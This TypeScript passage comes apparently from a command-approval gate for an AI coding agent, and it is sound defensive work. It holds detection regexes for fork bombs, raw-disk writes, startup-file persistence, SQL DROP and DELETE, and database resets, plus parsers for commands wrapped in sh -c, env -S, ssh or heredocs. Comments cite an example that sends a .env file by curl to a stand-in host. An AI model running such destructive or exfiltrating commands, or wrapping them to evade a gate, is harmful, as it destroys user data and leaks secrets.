  { re: />\s*\/dev\/sd[a-z]\b/, label: 'Writing to raw disk device' },
  { re: /:(){:|:&};:|:\(\)\s*\{\s*:\|:&\s*\};\s*:/, label: 'Fork bomb pattern' },

  // Tier 4 — persistence. An append to a startup file outlives every session, and it is the
  // classic first step of anything malicious.
  {
    re: />>?\s*(?:~|\$HOME|\/(?:Users|home)\/[^/\s]+)\/\.(?:zshrc|bashrc|bash_profile|zprofile|zshenv|profile|config\/fish\/config\.fish)\b/,
    label: 'Append to shell startup file (persists across sessions)',
  },

  // Tier 5 — databases. Uniquely unrecoverable: no reflog, no undo, and the model cannot see
  // what is in the database it is acting on. Matched as substrings rather than in verb position
  // because SQL arrives inside a quoted `-c`/`-e` argument, never as the command itself — which is
  // why they are the `content` patterns that read the raw text.
  { re: /\bdrop\s+(?:database|schema|table)\b/i, label: 'SQL DROP (irreversible)', content: true },
  // Uppercase-only for the bare form, so prose like "truncate the log" stays quiet; the explicit
  // `truncate table` spelling is unambiguous enough to match either case.
  {
    re: /\bTRUNCATE\s+(?:TABLE\s+)?[\w."`]+/,
    label: 'SQL TRUNCATE (empties a table)',
    content: true,
  },
  { re: /\btruncate\s+table\b/i, label: 'SQL TRUNCATE (empties a table)', content: true },
  {
    re: /\bdelete\s+from\b(?![^;]*\bwhere\b)/i,
    label: 'SQL DELETE with no WHERE (empties a table)',
    content: true,
  },
  {
    re: /\bredis-cli\b[^;|&]*\bflush(?:all|db)\b/i,
    label: 'Redis flush (drops every key)',
  },
  { re: /\bprisma\s+migrate\s+reset\b/, label: 'Database reset (prisma migrate reset)' },
  { re: /\brails\s+db:(?:drop|reset|purge)\b/, label: 'Database drop/reset (rails db:*)' },
  { re: /\bmanage\.py\s+(?:flush|sqlflush)\b/, label: 'Database flush (django manage.py)' },
  { re: /\balembic\s+downgrade\s+base\b/, label: 'Migration downgrade to base (alembic)' },
  // Global / persistent package installs — affect state outside the project
  {
    re: /\bnpm\s+(?:install|i|add)\b[^|;&]*\s-{1,2}g(?:lobal)?\b/,
    label: 'Global npm install (persistent system change)',
  },
  {
    re: /\bnpm\s+-{1,2}g(?:lobal)?\b[^|;&]*\b(?:install|i|add)\b/,
    label: 'Global npm install (persistent system change)',
  },
  {
    re: /\bpnpm\s+(?:install|i|add)\b[^|;&]*\s-{1,2}g(?:lobal)?\b/,
    label: 'Global pnpm install (persistent system change)',
  },
  {
    re: /\bpnpm\s+-{1,2}g(?:lobal)?\b[^|;&]*\b(?:install|i|add)\b/,
    label: 'Global pnpm install (persistent system change)',
  },
  { re: /\byarn\s+global\s+add\b/, label: 'Global yarn install (persistent system change)' },
  {
    re: /\bbun\s+(?:install|i|add)\b[^|;&]*\s-{1,2}g(?:lobal)?\b/,
    label: 'Global bun install (persistent system change)',
  },
  {
    re: /\bbun\s+-{1,2}g(?:lobal)?\b[^|;&]*\b(?:install|i|add)\b/,
    label: 'Global bun install (persistent system change)',
  },
  { re: /\bbrew\s+install\b/, label: 'Homebrew install (system-level)' },
  { re: /\bcargo\s+install\b/, label: 'Cargo install (global binary)' },
  { re: /\bgo\s+install\b/, label: 'Go install (global $GOBIN)' },
  { re: /\bpipx\s+install\b/, label: 'pipx install (global Python tool)' },
  { re: /\buv\s+tool\s+install\b/, label: 'uv tool install (global Python tool)' },
  { re: /\bgem\s+install\b/, label: 'Gem install (Ruby package)' },
  ...PACKAGE_PATTERNS,
  ...POLICY_PATTERNS,
];

// Destructive work an inline interpreter body does through its own stdlib, where no shell
// command exists for the patterns above to match — `node -e "…rmSync…"` is the case #206 names.
// Applied ONLY to extracted interpreter bodies, never to a whole command: `rmSync` is an
// ordinary identifier in this repo's own source, and matching it in a grep would be exactly the
// false positive that trains reflexive approval. Deliberately tiny — only the recursive and
// glob deletes, since a single-file unlink is as targeted as `rm file`, which is not gated.
const INTERPRETER_BODY_PATTERNS: Array<{ re: RegExp; label: string }> = [
  {
    re: /\b(?:rm|rmdir)Sync\s*\([^)]*recursive\s*:\s*true/,
    label: 'Recursive delete (fs.rmSync recursive)',
  },
  { re: /\bshutil\.rmtree\s*\(/, label: 'Recursive delete (shutil.rmtree)' },
  { re: /\bFileUtils\.rm_rf\s*\(/, label: 'Recursive delete (FileUtils.rm_rf)' },
  { re: /\bunlink\s+glob\b/, label: 'Delete files by glob (unlink glob)' },
];

// ssh flags that consume the following token, so the host is found by skipping past them rather
// than by taking the first non-flag word.
const SSH_ARG_FLAGS = new Set(
  'b c D E e F I i J L l m O o p Q R S W w'.split(' ').map(f => `-${f}`),
);

// Reads one shell word at the start of `rest`, unwrapping a single level of quoting. Returns the
// word and how far to advance; that is all the parsing a carrier argument needs, since anything
// more nested is past the one-level depth cap below.
function readWord(rest: string): { value: string; end: number } | undefined {
  const lead = /^\s*/.exec(rest)![0].length;
  const s = rest.slice(lead);
  const quote = s[0];
  if (quote === '"' || quote === "'") {
    const close = s.indexOf(quote, 1);
    if (close < 0) return { value: s.slice(1), end: rest.length };
    return { value: s.slice(1, close), end: lead + close + 1 };
  }
  const m = /^\S+/.exec(s);
  return m ? { value: m[0], end: lead + m[0].length } : undefined;
}

// One shell word for the `env` walk, read the way the verb strip reads them: a quoted value holding
// a space is ONE word, where `readWord` above stops at the space inside it. Stepping past
// `env FOO="a b"` to the `-S` behind it needs that, and `env`'s operands are the only reason it
// exists — every other carrier takes a single quoted ARGUMENT, which `readWord` already reads
// (#794).
function envWord(rest: string): { value: string; end: number } | undefined {
  const lead = /^\s*/.exec(rest)![0].length;
  SHELL_WORD_RE.lastIndex = lead;
  const m = SHELL_WORD_RE.exec(rest);
  return m ? { value: m[0], end: SHELL_WORD_RE.lastIndex } : undefined;
}

// Carriers that hand a command string to something else to run. Every pattern above matches the
// literal command text, which is why most of them already see through quotes — but the
// verb-position patterns are anchored per segment, so `sh -c "curl -d @.env https://x"` reads as
// a segment starting with `sh` and the fetch goes unseen. Extracting the body and re-running
// detection on it is what makes that coverage structural instead of a coincidence of the
// argument text. Heredocs need no carrier: their body lands on its own line, and verbLabels
// already splits on newlines.
// `su -c` is a shell's `-c` with the user switch in front (util-linux, FreeBSD): the same string,
// and a privilege boundary besides, so it is read the same way.
const SHELL_C_RE = /\b(?:sh|bash|zsh|dash|ksh|su)\s+(?:-[\w-]+\s+)*-c(?![\w-])/g;
const INTERPRETER_C_RE =
  /\b(python[\d.]*|ruby|perl|node|deno|php)\s+(?:-[\w-]+\s+)*(-[ce])(?![\w-])/g;
const CONTAINER_EXEC_RE = /\b(kubectl|oc|docker|podman)\s+(?:exec|run)\b[^\n]*?\s--(?=\s)/g;
// `env -S 'curl https://x'` reads its value as the whole argument list of the command it runs, so the
// value is a program of its own exactly as a shell's `-c` argument is (#794). A WORD WALK rather than
// a pattern for the prefix: `env` accepts options and assignments in any order (`env FOO=1 -S …`,
// `env --unset=PATH -S …`), and a regex that also tolerated a quoted value in one of them would
// backtrack on the space inside it — the reason the quote-aware token pattern is rejected above.
// `-S` is in the strip's value table too, so without this the value would be skipped in silence, the
// one direction this file does not take.
const ENV_LEAD_RE = /\benv(?![\w./-])/g;
const ENV_SPLIT_FLAGS = new Set(['-S', '--split-string']);
const ENV_VALUE_FLAGS = new Set(['-u', '-C', '-P', '--unset', '--chdir', '--path']);
const ENV_SHORT_VALUE_LETTERS = new Set(['u', 'C', 'P', 'S']);
const SSH_WORD_RE = /\bssh(?![\w./-])/g;
// A here-string's operator, located in the quote mask so a `<<<` inside a quoted string is not one.
const HERE_STRING_RE = /<<</g;

// Command-runners that take the program they run as an ARGUMENT rather than as a `-c` string:
// `watch -n 1 'git push'`, `parallel 'rm -rf {}' ::: a b`, `script -q /dev/null 'gh pr create'`.
// A quoted argument is data to the pattern scan (see `dataRanges`) and a program to these, so
// without a reader here the words inside one would lose their label — the `sh -c` shape one carrier
// over, and shape an unenumerated runner leaves to the sandbox instead of a dialog.
//
// The set is closed and short on purpose: a runner nobody enumerated costs an over-reported label
// (a quoted string the scan reads as data), which is the direction this file always errs in. The
// option tables are the runners' own; a flag nobody listed is skipped as a bare flag (`-n1`,
// `--will-cite`) rather than swallowing the word behind it, so an unlisted VALUE flag can only
// leave its value as the program's first word, never skip the program itself.
const RUNNER_WORD_RE = /\b(?:watch|parallel|script)(?![\w./-])/g;

// Whether the runner word at `at` is what its segment RUNS, rather than an argument to something
// else (`echo watch 'git push'`): the words before it have to be the carriers and assignments this
// file already walks past (`sudo -u me`, `timeout 5`, `env -i`, `time -p`) and nothing more, which
// is `skipCarrier`'s own walk. The tail is read off the RAW command while the separators come off
// the mask, so a `/usr/bin/watch` keeps its path and a quoted `watch` was never matched at all.
function runnerAtSegmentStart(command: string, view: string, at: number): boolean {
  let start = at;
  while (start > 0 && !';|&()\n'.includes(view[start - 1])) start--;
  const tail = command
    .slice(start, at)
    .replace(/\\\n/g, '  ')
    .replace(/[^\s=]*\/$/, '');
  // Glued to the text before it, the word is a value (`RSYNC_RSH=ssh`), not a command.
  if (/\S$/.test(tail)) return false;
  const ws = words(tail);
  let i = 0;
  while (i < ws.length) {
    if (ENV_ASSIGN_WORD_RE.test(ws[i])) {
      i++;
      continue;
    }
    if (ws[i] === 'command' && COMMAND_LOOKUP_RE.test(ws[i + 1] ?? '')) return false;
    const next = skipCarrier(ws, i);
    if (next < 0) return false;
    i = next;
  }
  return i === ws.length;
}

interface ProgramRunner {
  /** Options that consume the NEXT word as their value. */
  values: readonly string[];
  /** Non-option words the runner takes before the program (`script`'s FILE). */
  operands: number;
  /** An option whose VALUE is the program, separate or attached (`script -c`, `--command=…`). */
  programFlag?: readonly string[];
  /** A word that ends the program's text (`parallel`'s `:::` argv list). */
  stop?: string;
}

const PROGRAM_RUNNERS: Record<string, ProgramRunner> = {
  // `watch [-n SECONDS] command…`, and `-x`/`--exec` just runs it without a shell in between.
  watch: { values: ['-n', '--interval'], operands: 0 },
  parallel: {
    values: [
      '-j',
      '--jobs',
      '-a',
      '--arg-file',
      '-d',
      '--delimiter',
      '-I',
      '--replace',
      '-N',
      '--max-args',
      '-L',
      '--max-lines',
      '--colsep',
      '-S',
      '--sshlogin',
      '--sshloginfile',
      '--joblog',
      '--results',
      '--tagstring',
      '-C',
      '--transferfile',
    ],
    operands: 0,
    stop: ':::',
  },
  script: {
    values: [
      '-t',
      '--timing',
      '-T',
      '--log-timing',
      '-F',
      '--flush',
      '-E',
      '--echo',
      '-O',
      '--log-out',
      '-B',
      '--log-io',
      '-I',
      '--log-in',
      '-m',
      '--logging',
    ],
    operands: 1,
    programFlag: ['-c', '--command'],
  },
};

interface ShellWord {
  raw: string;
  value: string;
  start: number;
  end: number;
}

// One shell word at or after `from`, read the way the verb strip reads them (`SHELL_WORD_RE`), so a
// quoted word holding a space is ONE word.
function shellWordAt(text: string, from: number): ShellWord | undefined {
  let at = from;
  while (at < text.length && /\s/.test(text[at])) at++;
  if (at >= text.length) return undefined;
  SHELL_WORD_RE.lastIndex = at;
  const m = SHELL_WORD_RE.exec(text);
  if (!m) return undefined;
  return { raw: m[0], value: dequote(m[0]), start: at, end: SHELL_WORD_RE.lastIndex };
}

// Where the runner's own command ends: the first separator the quote mask leaves in view. A command
// chained after it (`watch 'git push' && echo hi`) is another command's words, and taking them would
// hand `detectAtDepth` text the runner never sees.
function runnerTextEnd(masked: string, from: number): number {
  for (let i = from; i < masked.length; i++) {
    const c = masked[i];
    if (c === ';' || c === '|' || c === '&' || c === '(' || c === ')' || c === '\n') return i;
  }
  return masked.length;
}

// What a runner hands over as its program: the slice from `from`, cut at the spec's stop word, and
// unwrapped when it is one quoted word (`watch 'git push'` → `git push`, `watch -n 1 git push` →
// `git push` off the whole slice).
function runnerProgram(rest: string, from: number, spec: ProgramRunner): string | undefined {
  const masked = maskQuoted(rest);
  let end = runnerTextEnd(masked, from);
  if (spec.stop) {
    for (let w = shellWordAt(rest, from); w && w.start < end; w = shellWordAt(rest, w.end)) {
      if (w.raw === spec.stop) {
        end = w.start;
        break;
      }
    }
  }
  const slice = rest.slice(from, end).trim();
  if (!slice) return undefined;
  const single = shellWordAt(slice, 0);
  return single && single.end === slice.length ? single.value : slice;
}

const MAX_NESTED_BODIES = 8;

function nestedBodies(command: string): Array<{ context: string; body: string; interp: boolean }> {
  const found: Array<{ context: string; body: string; interp: boolean }> = [];
  const push = (context: string, body: string, interp: boolean) => {
    const trimmed = body.trim();
    if (trimmed && trimmed !== command.trim() && found.length < MAX_NESTED_BODIES) {
      found.push({ context, body: trimmed, interp });
    }
  };

  for (const m of command.matchAll(SHELL_C_RE)) {
    const w = readWord(command.slice(m.index + m[0].length));
    if (w) push(`${m[0].trim().split(/\s+/)[0]} -c`, w.value, false);
  }
  for (const m of command.matchAll(INTERPRETER_C_RE)) {
    const w = readWord(command.slice(m.index + m[0].length));
    if (w) push(`${m[1]} ${m[2]}`, w.value, true);
  }
  // Everything after the `--` is the command run inside the container or pod.
  for (const m of command.matchAll(CONTAINER_EXEC_RE)) {
    push(`${m[1]} exec`, command.slice(m.index + m[0].length), false);
  }
  // A walk rather than one `readWord`, because `env` takes its options and its `VAR=value` operands
  // in any order. The words come off `SHELL_WORD_RE` — the strip's own reader — so a quoted value
  // holding a space (`env FOO="a b" -S …`) is one word and the `-S` behind it is reachable.
  for (const m of command.matchAll(ENV_LEAD_RE)) {
    let rest = command.slice(m.index + m[0].length);
    for (;;) {
      const w = envWord(rest);
      if (!w) break;
      const raw = rest.slice(0, w.end);
      rest = rest.slice(w.end);
      const word = dequote(w.value);
      if (ENV_SPLIT_FLAGS.has(word)) {
        const body = readWord(rest);
        if (body) push('env -S', body.value, false);
        break;
      }
      const attached = '--split-string=';
      if (word.startsWith(attached)) {
        // The value is read off the RAW word after the `=`, since `word` has it dequoted and
        // `readWord` knows how to unwrap the quotes it may still be wearing.
        const body = readWord(raw.slice(raw.indexOf('=') + 1));
        if (body) push('env -S', body.value, false);
        break;
      }
      // Anything `env` runs a command with has to be an option or a `VAR=value`; the first other
      // word is that command, and it is not a split string.
      if (!word.startsWith('-') && !ENV_ASSIGN_WORD_RE.test(word)) break;
      // A short bundle, read as getopt reads it (see `wrapperOptionValue`): the first value-taking
      // letter takes the rest of the word, or the next word when it is last. `-iS "curl …"` and
      // `-S'curl …'` are both a split string, and skipping them would hide the command (#843 review).
      const bundle = /^-[a-zA-Z]/.test(w.value) && !w.value.startsWith('--') ? w.value : '';
      const at = [...bundle].findIndex((c, i) => i > 0 && ENV_SHORT_VALUE_LETTERS.has(c));
      if (at > 0) {
        const attachedValue = at < bundle.length - 1;
        if (bundle[at] === 'S') {
          const body = attachedValue ? readWord(bundle.slice(at + 1)) : readWord(rest);
          if (body) push('env -S', body.value, false);
          break;
        }
        if (!attachedValue) {
          const arg = envWord(rest);
          if (!arg) break;
          rest = rest.slice(arg.end);
        }
        continue;
      }
      if (ENV_VALUE_FLAGS.has(word)) {
        const arg = envWord(rest);
        if (!arg) break;
        rest = rest.slice(arg.end);
      }
    }
  }
  // `ssh [flags] host <command…>`: skip the flags and their arguments, skip the host, and the
  // rest is what runs on the far side — quoted as one word or spelled out as several.
  // The lead is a word walk, not a regex, so a carrier's options and quoted values are read as the
  // shell reads them (#1321). Its view keeps a `$(…)` inside double quotes, which is command text.
  // A backtick opens a command as `(` does, and `runnerAtSegmentStart` stops at the latter.
  const sshView = /\bssh\b/.test(command) ? maskShellData(command).replace(/`/g, '(') : '';
  for (const m of sshView.matchAll(SSH_WORD_RE)) {
    if (!runnerAtSegmentStart(command, sshView, m.index)) continue;
    let rest = command.slice(m.index + m[0].length);
    let word = readWord(rest);
    while (word && word.value.startsWith('-')) {
      rest = rest.slice(word.end);
      if (SSH_ARG_FLAGS.has(word.value)) {
        const arg = readWord(rest);
        if (!arg) break;
        rest = rest.slice(arg.end);
      }
      word = readWord(rest);
    }
    if (!word) continue;
    rest = rest.slice(word.end);
    const body = readWord(rest);
    // A single quoted argument is the whole remote command; otherwise take the rest verbatim.
    push('ssh', body && body.end >= rest.trimEnd().length ? body.value : rest, false);
  }
  // A here-string hands a shell its PROGRAM as one quoted word on the operator's own line
  // (`bash <<< 'git push'`) — a heredoc's shape with no body for the heredoc readers to find. The
  // word is data to the pattern scan like any other quoted argument, so without a reader here its
  // words carried no label at all. The stage before `<<<` has to be one that runs its stdin — a
  // shell, behind any wrapper's flags, or `at` — because `echo x <<< 'git push'` and
  // `cat <<< 'git push'` only pass the word along; and only a QUOTED word is read, since the scan
  // already sees a bare one (`bash <<< git push`).
  if (command.includes('<<<')) {
    const view = maskQuoted(command);
    for (const m of view.matchAll(HERE_STRING_RE)) {
      let start = m.index;
      while (start > 0 && !';|&()\n'.includes(view[start - 1])) start--;
      const stage = command.slice(start, m.index);
      if (!readsAsShell(stage)) continue;
      const w = shellWordAt(command, m.index + 3);
      if (!w || !/^\$?['"]/.test(w.raw)) continue;
      const ws = words(stage);
      const reader =
        ws.find(namesShell) ??
        ws.find(word => STDIN_PROGRAM_READERS.has(word.slice(word.lastIndexOf('/') + 1)));
      push(reader ? `${reader} <<<` : 'here-string', w.value, false);
    }
  }
  // A program-runner's argument (`watch`, `parallel`, `script`): walk past its own options and
  // operands word by word, then read what is left of its command as the program.
  if (/\b(?:watch|parallel|script)(?![\w./-])/.test(command)) {
    const view = maskQuoted(command);
    for (const m of view.matchAll(RUNNER_WORD_RE)) {
      if (!runnerAtSegmentStart(command, view, m.index)) continue;
      const name = m[0];
      const spec = PROGRAM_RUNNERS[name];
      const rest = command.slice(m.index + name.length);
      let at = 0;
      let operands = spec.operands;
      for (;;) {
        const w = shellWordAt(rest, at);
        if (!w) break;
        at = w.end;
        const flag = w.raw.startsWith('-')
          ? spec.programFlag?.find(
              f =>
                w.raw === f ||
                w.raw.startsWith(`${f}=`) ||
                (!f.startsWith('--') && w.raw.startsWith(f)),
            )
          : undefined;
        if (flag) {
          if (w.raw === flag) {
            const value = shellWordAt(rest, at);
            if (value) push(name, value.value, false);
          } else {
            push(name, dequote(w.raw.slice(flag.length).replace(/^=/, '')), false);
          }
          break;
        }
        if (w.value.startsWith('-')) {
          if (spec.values.includes(w.value)) {
            const value = shellWordAt(rest, at);
            if (!value) break;
            at = value.end;
          }
          continue;
        }
        if (operands > 0) {
          operands--;
          continue;
        }
        const body = runnerProgram(rest, w.start, spec);
        if (body) push(name, body, false);
        break;
      }
    }
  }
  return found;
}

// An interpreter reading its PROGRAM from stdin rather than from an argument: `python3 -`, `node -`,
// `ruby -`, `perl -`. The body arrives by heredoc, so the shell pastes it — nothing quote-parses a
// body and the verb readers are blind to it (#699) — but the pasted text is code, not data, and a
// script that shells out runs those commands for real. The sandbox does not cover that: signals are
// not confined (`pkill`, `killall`), docker's socket is allowed, and a loopback cluster (kind,
// minikube) is reachable by `kubectl` (#750).
//
// It is deliberately NOT read as a nested body the way a `-c` argument is. Handing the whole body to
// `detectAtDepth` would re-open #699: a `;` in a string literal in a pasted body splits a segment
// there as soon as nothing marks the body, which is what `verbData` suppresses for the outer pass.
// So what is read here is narrow, and only in the direction that cannot hide anything:
//
//   - `INTERPRETER_BODY_PATTERNS` over the whole body (they are specific enough to run on text);
//   - the verb readers over the STRING ARGUMENTS of a shell-out call site, and nothing else.
//
// Call sites only, not every string literal — `print("x; pkill y")` is data, and reading it is
// exactly #699's false positive. The cost of the narrow reading is the other direction: a command
// assembled at runtime (`os.system("pk" + "ill node")`) is still not seen.
// A flag arm may carry `=value` (`node --input-type=module -`), which is otherwise a word past it.
// The `-` is optional: with no script operand at all each of the four reads its program from stdin
// too, and `python3 <<'PY'` is the spelling models write most. Bare, the flags must run to the end of
// the command (a redirect, a separator, the line's end), or the next word is the script.
const INTERPRETER_STDIN_RE =
  /\b(python[\d.]*|ruby|perl|node)((?:\s+-[\w-]+(?:=[^\s]+)?)*)(?:\s+(-)(?![\w.=-])|(?=[ \t]*(?:[<>|;&)\n]|\d+>|$)))/g;
// A last flag that takes the program (`-c`, `-e`) or a module (`-m`) as its value: the program is
// not on stdin, and in the masked view the quoted value is blank, so it reads as a bare interpreter.
const PROGRAM_FLAG_RE = /\s(?:-[cemEp]|--eval|--print)$/;
// `stdinBodies`' pre-test: the two walks it needs (a quote mask, a heredoc scan) cost more than the
// rest of the command's detection put together. A name alone is not rare enough — `node` is in every
// `node_modules` path — but every body this reader finds is a heredoc, so a command with no `<<` has
// none. Not the /g/ pattern above, whose `lastIndex` `matchAll` inherits.
const INTERPRETER_NAME_RE = /\b(?:python|ruby|perl|node)/;

// Where an interpreter hands a string to a shell. `os.popen` is `os.system` with a pipe, and
// `system` alone is Ruby's and Perl's spelling of it; `subprocess.*` and `child_process.*` are the
// whole module, since every entry point takes the same argv. A `node -` body usually reaches the
// module through `require`, and a named import strips the qualifier entirely, so the spellings that
// reach the same call are here too — the sync ones are Node's own names and appear nowhere else,
// while bare `exec`/`spawn` also name a database client, and those keep their qualifier.
const SHELL_OUT_CALL_RE =
  /\b(?:os\s*\.\s*(?:system|popen)|subprocess\s*\.\s*[A-Za-z_]\w*|child_process\s*\.\s*\w+|childProcess\s*\.\s*\w+|require\s*\(\s*['"]child_process['"]\s*\)\s*\.\s*\w+|execSync|execFileSync|spawnSync|system)\s*\(\s*/g;

// The shell command a call hands over: a plain literal (`os.system("…")`), an `f`/`r`/`b`-prefixed
// or triple-quoted one, or an argv — a list (`subprocess.run(["git", "push", "--force"])`), a
// program followed by its list (`execFileSync("git", ["push"])`, `spawn`), or a program followed by
// its words (Ruby's and Perl's `system("git", "push")`). An argv is joined back into the command it
// spells, each element quoted, so `["sh", "-c", "pkill node"]` keeps its `-c` body one word. A
// variable, a `.format` template or a concatenation is not text this file can read, and guessing at
// one would put words in the command that the shell never sees; an argv stops at its first one.
function callArgument(text: string, from: number): string | undefined {
  let at = skipSpace(text, from);
  const parts: string[] = [];
  let argv = false;
  const readList = () => {
    argv = true;
    at++;
    for (;;) {
      const lit = readLiteral(text, skipSpace(text, at));
      if (!lit) return false;
      parts.push(lit.value);
      at = skipSpace(text, lit.end);
      if (text[at] !== ',') return text[at] === ']' || text[at] === ')';
      at++;
    }
  };
  if (text[at] === '[' || text[at] === '(') {
    readList();
  } else {
    const lit = readLiteral(text, at);
    if (!lit) return undefined;
    parts.push(lit.value);
    at = skipSpace(text, lit.end);
    // Further arguments are the program's words only while they are literals or a closed list.
    while (text[at] === ',') {
      at = skipSpace(text, at + 1);
      if (text[at] === '[') {
        readList();
        break;
      }
      const next = readLiteral(text, at);
      if (!next) break;
      argv = true;
      parts.push(next.value);
      at = skipSpace(text, next.end);
    }
  }
  if (!parts.length) return undefined;
  if (!argv) return parts[0] || undefined;
  // A shell's `-c` element IS the command, and a call argument is read one level deep, where the
  // `-c` reader does not run — so it is handed over unwrapped.
  if (parts.length >= 3 && SHELL_ARGV0_RE.test(parts[0]) && /^-\w*c$/.test(parts[1]))
    return parts[2];
  return parts.map(shellQuote).join(' ');
}

const SHELL_ARGV0_RE = /(?:^|\/)(?:ba|z|da|k)?sh$/;

function skipSpace(text: string, at: number): number {
  while (at < text.length && /\s/.test(text[at])) at++;
  return at;
}

// One string literal at `at`, with the index past its closing quote. A triple quote opens a
// Python block string, which a single `"` would read as an empty literal followed by text.
function readLiteral(text: string, at: number): { value: string; end: number } | undefined {
  const m = /^[A-Za-z]{0,2}("""|'''|['"`])/.exec(text.slice(at));
  if (!m) return undefined;
  const quote = m[1];
  const start = at + m[0].length;
  let i = start;
  for (; i < text.length; i++) {
    if (text[i] === '\\') i++;
    else if (text.startsWith(quote, i)) break;
  }
  if (i >= text.length) return undefined;
  // A raw literal (`r"…"`, `rb"…"`) keeps its backslashes: `\n` there is two characters, not a
  // line break, and reading it as one would label a second command the shell never runs.
  const raw = /r/i.test(m[0].slice(0, -quote.length));
  const body = text.slice(start, i);
  return { value: raw ? body : unescapeLiteral(body), end: i + quote.length };
}

// An argv element as the one shell word it was: a bare word stays bare, anything else is quoted.
function shellQuote(word: string): string {
  return /^[\w@%+=:,./-]+$/.test(word) ? word : `'${word.replace(/'/g, `'\\''`)}'`;
}

// The escapes that change the command's SHAPE, so an argument spelled on one source line reads as
// the two commands the shell will run: `os.system("curl x\npkill y")` is a `pkill` line. Everything
// else is left alone — `\d` in a regex in the same string is not this file's business.
function unescapeLiteral(s: string): string {
  return s.replace(/\\(?:([nrt])|(['"\\`]))/g, (_m, esc: string | undefined, ch: string) =>
    esc === 'n' ? '\n' : esc === 'r' ? '\r' : esc === 't' ? '\t' : ch,
  );
}

// The commands a body hands to a shell, capped like the nested bodies themselves: a body with more
// call sites than that is a script, and past a handful the labels say the same thing.
function shellOutStrings(body: string): string[] {
  const out: string[] = [];
  for (const m of body.matchAll(SHELL_OUT_CALL_RE)) {
    if (out.length >= MAX_NESTED_BODIES) break;
    const arg = callArgument(body, m.index + m[0].length);
    if (arg) out.push(arg);
  }
  return out;
}

// Whether the newline at `nl` is escaped by an odd run of backslashes before it.
function continues(command: string, nl: number): boolean {
  if (nl <= 0 || command[nl] !== '\n') return false;
  let n = 0;
  while (nl - 1 - n >= 0 && command[nl - 1 - n] === '\\') n++;
  return n % 2 === 1;
}

// A `&` that ends a command, not one inside a redirect (`2>&1`, `&>f`, `<&3`).
function isCommandAmpersand(view: string, i: number): boolean {
  return view[i] === '&' && view[i - 1] !== '>' && view[i - 1] !== '<' && view[i + 1] !== '>';
}

// Where the pipeline holding `at` begins on its line: past the last `;`, `&`, `||` or `(` before it.
function pipelineStart(view: string, lineStart: number, at: number): number {
  for (let i = at - 1; i >= lineStart; i--) {
    const c = view[i];
    if (c === ';' || c === '(' || isCommandAmpersand(view, i)) return i + 1;
    if (c === '|' && view[i - 1] === '|') return i + 1;
  }
  return lineStart;
}

// Where the command starting before `from` ends on its line: the first `;`, `&`, `|` or `)`.
function commandEnd(view: string, from: number, lineEnd: number): number {
  for (let i = from; i < lineEnd; i++) {
    const c = view[i];
    if (c === ';' || c === '|' || c === ')' || isCommandAmpersand(view, i)) return i;
  }
  return lineEnd;
}

// The stdin bodies of the interpreters above. Failures here go the same way as everywhere else in the
// nested-body readers: a body that cannot be found costs nothing extra, and one that cannot be
// bounded (an unreadable lexer) over-reports.
function stdinBodies(command: string): Array<{ context: string; body: string }> {
  if (!command.includes('<<') || !INTERPRETER_NAME_RE.test(command)) return [];
  const found: Array<{ context: string; body: string }> = [];
  // A `python3 -` inside a quoted argument runs no interpreter: it is another command's text.
  const view = maskQuoted(command);
  const scan = scanHeredocs(command);
  for (const m of view.matchAll(INTERPRETER_STDIN_RE)) {
    if (found.length >= MAX_NESTED_BODIES) break;
    if (!m[3] && PROGRAM_FLAG_RE.test(m[2])) continue;
    const at = m.index!;
    const context = m[3] ? `${m[1]} -` : m[1];
    const lineStart = command.lastIndexOf('\n', at - 1) + 1;
    const nl = command.indexOf('\n', at);
    // A line continued by a backslash puts the body after the NEXT newline (or the pipeline before
    // the previous one), where the walk below cannot follow it. Like an unreadable lexer, that
    // reads the whole command as the body: it can only add labels.
    if (scan.uncertain || continues(command, nl) || continues(command, lineStart - 1)) {
      if (command.includes('<<')) found.push({ context, body: command });
      continue;
    }
    const lineEnd = nl === -1 ? command.length : nl;
    // The body lands on the stdin of the command its operator sits on, and the interpreter reads it
    // when that command is its own or one the pipe hands it on from (`cat <<'PY' | python3 -`). So
    // every heredoc from the start of the interpreter's pipeline to the end of its own command
    // counts, and none behind a `;` or `&&`, which is another command's input.
    const from = pipelineStart(view, lineStart, at);
    const to = commandEnd(view, at + m[0].length, lineEnd);
    for (const h of scan.heredocs) {
      if (h.opAt < from || h.opAt >= to) continue;
      if (found.length >= MAX_NESTED_BODIES) break;
      found.push({ context, body: command.slice(h.bodyStart, h.bodyEnd) });
    }
  }
  return found;
}

// Two checks read the working tree, because the command text alone cannot answer them: whether
// `npx vitest` fetches anything, and whether `git checkout App.tsx` names a branch or a file.
// Without a cwd both fall back to the text — npx flags, checkout stays with the regexes above.

// Each segment with the directory it runs in, leading `cd` hops applied.
function* segmentsWithDir(
  command: string,
  cwd: string,
): Generator<{ dir: string; words: string[] }> {
  const stripped = stripHeredocs(command);
  let dir = cwd;
  for (const raw of splitSegments(stripped, maskQuoted(stripped))) {
    const ws = words(raw.trim());
    if (ws[0] === 'cd') {
      if (ws[1]) dir = resolve(dir, expandHome(ws[1]));
      continue;
    }
    yield { dir, words: ws };
  }
}

function expandHome(path: string): string {
  return path === '~' || path.startsWith('~/') ? homedir() + path.slice(1) : path;
}

// npx and bunx run a binary the project already installed without touching the registry, and that
// is most of what a model runs through them (`npx vitest run`, `npx tsc --noEmit`: 188 of 267
// flags across a real session history). Flagging those trained exactly the reflexive approval the
// gate cannot afford. Anything that could fetch still flags: a flag asking for a package, a
// versioned or scoped name, a name with no local binary.
//
// Read off each segment's VERB, like every verb-position pattern, so the word as an argument
// (`grep -rn npx src/`, `which npx`) is no execution (#1321).
const NPX_NAMES = new Set(['npx', 'bunx']);
const NPX_FETCH_FLAG_RE = /^(?:-y|--yes|-p|--package|-c|--call)(?:=|$)/;
const NPX_VERSION_FLAGS = new Set(['-v', '--version']);
const FIND_EXEC_FLAGS = new Set(['-exec', '-execdir', '-ok', '-okdir']);
// A redirection written as one word (`2>/dev/null`), or the `2>` that splitting at the `&` of `2>&1`
// leaves behind.
const REDIRECT_WORD_RE = /^\d*>/;

function remoteExecLabel(reads: SegmentRead[], cwd: string | undefined): string | undefined {
  let dir = cwd;
  let outer = false;
  for (const read of reads) {
    // The outer pass reads the command again from its start, so its `cd` hops start over too.
    if (read.outer && !outer) {
      outer = true;
      dir = cwd;
    }
    // A fragment's first word is the middle of a word of the command around it, which the outer
    // pass reads whole.
    if (read.fragment) continue;
    const list = lexSegment(read.quoted).words;
    if (list[0] === 'cd') {
      if (dir && list[1]) dir = resolve(dir, expandHome(list[1]));
